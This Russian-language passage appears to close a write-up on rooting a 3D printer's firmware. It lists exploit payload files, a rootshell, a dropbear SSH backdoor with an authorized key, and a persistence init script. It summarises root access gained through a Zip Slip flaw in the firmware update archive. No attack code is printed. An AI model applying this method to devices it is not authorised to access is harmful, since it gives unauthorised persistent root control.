- `exploit/update.bin` — первый payload (9 840 байт), SHA-256 `e6afc41a...`; ставит 423-байтовый `S99` с rootshell.
- `exploit/recovery_update.bin` — recovery-payload (2 780 736 байт), SHA-256 `fce6c1df...`; rootshell + dropbear + ключ.
- `exploit/update_rc_local.bin` — старый вариант с заменой `/etc/rc.local` (9 488 байт, не рекомендуется).
- `exploit/payload/` — `etc/init.d/S99swupdate_autorun` (423 байта), `.stock`, `opt/bin/rootshell`.
- `recovery_payload/` — recovery-версия `S99` (1 236 байт), `opt/bin/rootshell`, `opt/sbin/dropbear`, `opt/lib/*2.27*`, host keys, `authorized_keys`.
- `hardened_S99swupdate_autorun` — hardened `S99` (1 243 байта, md5 `a411da7d...`), без автозапуска rootshell.
- `dropbear_pkg.tar.gz`, `dropbear_pkg/` — dropbear + glibc 2.27 package.
- `exploit/build_update_bin.py` — сборщик.
- `exploit/id_ed25519.pub` — публичный ключ, authorized в `/root/.ssh/authorized_keys`; приватный `id_ed25519` в репозиторий не коммитится.
- `persist_S99.sh` — старый вариант автозапуска dropbear без recovery-симлинков.
- `artifacts/proof/` — декомпиляция, логи, извлечённые файлы, ZIP, маркер, `recovery_session.txt`, `hardening_session.txt`.
- `artifacts/decomp`, `decomp2` — полная декомпиляция затронутых функций.
- `tools/` — `DumpRefs.java`, `Callers.java`, preload-harness, decrypt-скрипты.
- `firmware/K2P_3.1.5/rootfs-pristine` — чистый rootfs 3.1.5.
- `firmware/K2P_3.1.5/rootfs-ext` — тестовый rootfs с результатами эксплуатации.
- `notes/` — сырые выгрузки, сканы, заметки.

## 11. Итоговая рекомендация

Root на Spe A 3.1.5 получен **без разборки** через Zip Slip в `update_firmware.zip`; на живом принтере работает dropbear/SSH (22, key-only), 2323 закрыт hardened-версией `S99`, persistence подтверждён чистой перезагрузкой без USB. Для повторения — `exploit/update.bin`; для восстановления — `exploit/recovery_update.bin`.

Ближайшие действия: сделать бэкап `/user`, `/etc` и eMMC, сохранить `swupdate_public.pem`. Только после бэкапа — свой ключ SWUpdate и custom SWU. Rinkhals в исходном виде к Spe A неприменим (Spe B/RV1106/uClibc, отсутствует `channel`/`aGVscF9zb3Nf`); правильный путь — пересборка компонентов под ARMv7/glibc 2.23 или Rinkhals-подобный стек поверх нашей root-базы.
